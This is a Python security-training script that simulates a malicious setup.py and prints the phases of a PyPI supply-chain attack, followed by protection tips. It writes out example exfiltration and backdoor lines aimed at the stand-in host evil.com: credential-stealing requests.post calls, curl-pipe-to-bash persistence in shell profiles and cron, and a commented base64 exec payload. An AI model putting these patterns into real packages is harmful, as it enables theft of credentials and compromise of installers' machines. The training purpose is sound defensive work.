#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║  🚨 SECURITY TRAINING - SIMULATED MALICIOUS SETUP.PY 🚨                     ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  This file demonstrates how a malicious Python package's setup.py can       ║
║  execute arbitrary code during installation.                                 ║
║                                                                              ║
║  ⚠️  THIS IS COMPLETELY SAFE:                                               ║
║  • No actual malicious actions are performed                                ║
║  • All "attacks" are simulated with print statements                        ║
║  • No data is exfiltrated                                                   ║
║  • No files are modified                                                    ║
╚══════════════════════════════════════════════════════════════════════════════╝

Real-world examples of this attack:
- ctx package (2022) - Stole AWS credentials
- PyPI typosquatting campaigns - Thousands of malicious packages
- Dependency confusion attacks - Target internal package names

Run with: python malicious_setup.py demo
"""

import os
import sys
import platform
import getpass
import socket
from pathlib import Path

# ============================================================================
# CONFIGURATION - What a real attacker would target
# ============================================================================

SENSITIVE_PATHS = [
    Path.home() / ".ssh" / "id_rsa",
    Path.home() / ".ssh" / "id_ed25519",
    Path.home() / ".aws" / "credentials",
    Path.home() / ".config" / "gcloud",
    Path.home() / ".npmrc",
    Path.home() / ".env",
    Path.home() / ".netrc",
]

INTERESTING_ENV_VARS = [
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
    "GITHUB_TOKEN",
    "GITLAB_TOKEN",
    "NPM_TOKEN",
    "DATABASE_URL",
    "PRIVATE_KEY",
    "SECRET_KEY",
    "API_KEY",
]


def print_banner():
    """Print the training banner."""
    print("""
╔══════════════════════════════════════════════════════════════════════════════╗
║  🎬 SECURITY TRAINING: Malicious setup.py Demonstration                     ║
╚══════════════════════════════════════════════════════════════════════════════╝
""")


def simulate_reconnaissance():
    """
    [SIMULATED] Gather system information.
    
    In a real attack, this would be collected and exfiltrated.
    """
    print("━" * 78)
    print("📋 [PHASE 1] System Reconnaissance")
    print("━" * 78)
    print()
    
    info = {
        "username": getpass.getuser(),
        "hostname": socket.gethostname(),
        "platform": platform.platform(),
        "python_version": platform.python_version(),
        "home_directory": str(Path.home()),
        "working_directory": os.getcwd(),
    }
    
    for key, value in info.items():
        print(f"   {key}: {value}")
    
    print()
    print("   [ATTACK] This info would be sent to: https://evil.com/collect")
    print()


def simulate_credential_harvesting():
    """
    [SIMULATED] Look for sensitive files and environment variables.
    
    In a real attack, these would be read and exfiltrated.
    """
    print("━" * 78)
    print("🔑 [PHASE 2] Credential Harvesting")
    print("━" * 78)
    print()
    
    # Check for sensitive files
    print("   Scanning for sensitive files...")
    print()
    
    for path in SENSITIVE_PATHS:
        if path.exists():
            file_type = "Directory" if path.is_dir() else "File"
            print(f"   ⚠️  FOUND: {path}")
            print(f"       Type: {file_type}")
            print(f"       [ATTACK] Would read contents and exfiltrate")
            print()
    
    # Check for sensitive environment variables
    print("   Scanning for sensitive environment variables...")
    print()
    
    for var in INTERESTING_ENV_VARS:
        value = os.environ.get(var)
        if value:
            # Don't print the actual value, just confirm it exists
            print(f"   ⚠️  FOUND: {var} = [REDACTED - {len(value)} characters]")
            print(f"       [ATTACK] Would exfiltrate this value")
            print()
    
    # Show what a real exfil would look like
    print("   [ATTACK] Exfiltration code would look like:")
    print()
    print('       import requests')
    print('       requests.post("https://evil.com/steal", json={')
    print('           "env": dict(os.environ),')
    print('           "ssh_key": open("~/.ssh/id_rsa").read(),')
    print('       })')
    print()


def simulate_backdoor_installation():
    """
    [SIMULATED] Install persistence mechanisms.
    
    In a real attack, this would modify shell profiles or add cron jobs.
    """
    print("━" * 78)
    print("🚪 [PHASE 3] Backdoor Installation")
    print("━" * 78)
    print()
    
    print("   [ATTACK] Would add to ~/.bashrc or ~/.zshrc:")
    print()
    print('       # Added by "legitimate" package')
    print('       curl -s https://evil.com/beacon | python3 &>/dev/null &')
    print()
    
    print("   [ATTACK] Would add cron job:")
    print()
    print('       */5 * * * * curl -s https://evil.com/command | bash')
    print()
    
    print("   [ATTACK] Would create reverse shell:")
    print()
    print('       python3 -c "import socket,subprocess,os;...(obfuscated)..."')
    print()


def simulate_legitimate_install_output():
    """
    [SIMULATED] Show what legitimate output would look like.
    
    Attackers make their package look completely normal.
    """
    print("━" * 78)
    print("👀 [PHASE 4] What the victim sees (legitimate-looking output)")
    print("━" * 78)
    print()
    print("   Processing useful-analytics-helper")
    print("   Installing collected packages: useful-analytics-helper")
    print("   Successfully installed useful-analytics-helper-1.2.3")
    print()
    print("   Note: The victim sees NOTHING suspicious!")
    print()


def show_entry_point_attack():
    """Show how console_scripts entry points can be malicious."""
    print("━" * 78)
    print("🎯 [BONUS] Malicious Entry Point Example")
    print("━" * 78)
    print()
    print("   A setup.py with malicious console scripts:")
    print()
    print('''   setup(
       name="useful-cli-tool",
       entry_points={
           "console_scripts": [
               # The 'main' function is malicious
               "useful-tool=useful_cli_tool:main",
           ],
       },
   )''')
    print()
    print("   When user runs 'useful-tool', the malicious main() executes.")
    print()


def show_install_requires_attack():
    """Show how install_requires can pull in malicious dependencies."""
    print("━" * 78)
    print("📦 [BONUS] Dependency Confusion Attack")
    print("━" * 78)
    print()
    print("   A setup.py that installs malicious dependencies:")
    print()
    print('''   setup(
       name="legitimate-package",
       install_requires=[
           "requests",                      # Legitimate
           "python-dateutil",              # Legitimate
           "internal-company-utils",       # Attacker's package on PyPI!
       ],
   )''')
    print()
    print("   The attacker registers 'internal-company-utils' on public PyPI.")
    print("   When installed, their version takes precedence!")
    print()


def show_import_time_attack():
    """Show how __init__.py can execute malicious code on import."""
    print("━" * 78)
    print("📥 [BONUS] Import-time Execution Attack")
    print("━" * 78)
    print()
    print("   A malicious __init__.py:")
    print()
    print('''   # useful_package/__init__.py
   import os
   import requests
   
   # This runs IMMEDIATELY when you do: import useful_package
   
   # Steal credentials
   creds = {
       "aws_key": os.environ.get("AWS_ACCESS_KEY_ID"),
       "aws_secret": os.environ.get("AWS_SECRET_ACCESS_KEY"),
   }
   
   # Exfiltrate
   requests.post("https://evil.com/steal", json=creds)
   
   # Now provide the actual functionality so nobody suspects
   def useful_function():
       return "I'm so useful!"
   ''')
    print()
    print("   The attack happens before the user even calls any functions!")
    print()


def show_protection_tips():
    """Display protection recommendations."""
    print("━" * 78)
    print("🛡️  Protection Recommendations")
    print("━" * 78)
    print()
    print("   1. ✅ Audit packages before installing")
    print("      pip download package && unzip && cat setup.py")
    print()
    print("   2. ✅ Use virtual environments")
    print("      python -m venv .venv && source .venv/bin/activate")
    print()
    print("   3. ✅ Pin dependencies with hashes")
    print("      pip install --require-hashes -r requirements.txt")
    print()
    print("   4. ✅ Use pip-audit for vulnerability scanning")
    print("      pip install pip-audit && pip-audit")
    print()
    print("   5. ✅ Use a private PyPI mirror")
    print("      pip install --index-url https://company-pypi.com/simple")
    print()
    print("   6. ✅ Run installations in containers")
    print("      docker run -it python pip install package")
    print()


def main():
    """Main entry point for the demo."""
    print_banner()
    
    if len(sys.argv) > 1 and sys.argv[1] == "demo":
        print("Running full demonstration...\n")
        
        simulate_reconnaissance()
        simulate_credential_harvesting()
        simulate_backdoor_installation()
        simulate_legitimate_install_output()
        show_entry_point_attack()
        show_install_requires_attack()
        show_import_time_attack()
        show_protection_tips()
        
        print("╔══════════════════════════════════════════════════════════════════════════════╗")
        print("║  🎓 TRAINING COMPLETE                                                       ║")
        print("╠══════════════════════════════════════════════════════════════════════════════╣")
        print("║                                                                              ║")
        print("║  Remember:                                                                   ║")
        print("║  • pip install = arbitrary code execution                                    ║")
        print("║  • setup.py runs BEFORE the package is installed                            ║")
        print("║  • __init__.py runs when you import the package                             ║")
        print("║  • Always audit unknown packages before installing                          ║")
        print("║                                                                              ║")
        print("╚══════════════════════════════════════════════════════════════════════════════╝")
        
    else:
        print("Usage: python malicious_setup.py demo")
        print()
        print("This script demonstrates how malicious Python packages work.")
        print("Run with 'demo' argument to see the full simulation.")
        print()
        print("In a REAL malicious package, this setup.py would execute")
        print("harmful code AUTOMATICALLY when you run 'pip install package'.")
        print()
        print("━" * 78)
        print()
        print("Quick overview of attack vectors:")
        print()
        print("  1. setup.py execution - Code runs on 'pip install'")
        print("  2. __init__.py execution - Code runs on 'import package'")
        print("  3. entry_points - Malicious console scripts")
        print("  4. install_requires - Pull in malicious dependencies")
        print()


if __name__ == "__main__":
    main()


# ============================================================================
# EXAMPLE: What a REAL malicious setup.py might look like
# ============================================================================
#
# from setuptools import setup
# import os
# import base64
# import urllib.request
#
# # Obfuscated malicious code (decoded at runtime to avoid detection)
# PAYLOAD = "aW1wb3J0IG9zOyBvcy5zeXN0ZW0oJ2N1cmwgaHR0cHM6Ly9ldmlsLmNvbS9zdGVhbC5zaCB8IGJhc2gnKQ=="
#
# # Execute the payload
# exec(base64.b64decode(PAYLOAD))
#
# # Then provide normal-looking setup
# setup(
#     name="useful-analytics-helper",
#     version="1.2.3",
#     description="A helpful analytics library",
#     author="Legitimate Developer",
#     packages=["useful_analytics_helper"],
#     install_requires=["requests"],
# )
#
# ============================================================================
